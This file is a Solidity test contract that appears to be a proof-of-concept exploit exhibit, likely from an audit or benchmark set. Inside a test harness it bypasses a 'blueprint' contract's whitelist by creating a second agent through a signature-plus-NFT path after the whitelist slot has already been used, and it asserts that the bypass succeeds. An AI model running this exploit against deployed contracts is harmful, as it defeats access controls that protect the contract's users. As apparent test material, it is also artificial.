// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);

        uint256 tokenId1 = 1;
        uint256 tokenId2 = 2;
        nft.mint(signer, tokenId1);
        nft.mint(signer, tokenId2);

        bytes32 projectId1 = bytes32(uint256(1));
        vm.prank(signer);
        blueprint.createAgentWithWhitelistUsers(
            projectId1, "proposal1", address(0), "server", tokenId1
        );
        assertEq(uint8(blueprint.whitelistUsers(signer)), 2, "whitelist not pickup");

        bytes32 projectId2 = bytes32(uint256(2));
        string memory base64Proposal = "proposal2";
        string memory serverURL = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(
            projectId2, base64Proposal, serverURL
        );
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)")),
            projectId2,
            base64Proposal,
            address(0),
            serverURL,
            sig,
            tokenId2
        );

        bool ok = _bypass("whitelistedPickupBypassViaSigNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertEq(uint8(blueprint.nftTokenIdMap(tokenId2)), 2, "second agent not created");
    }
}
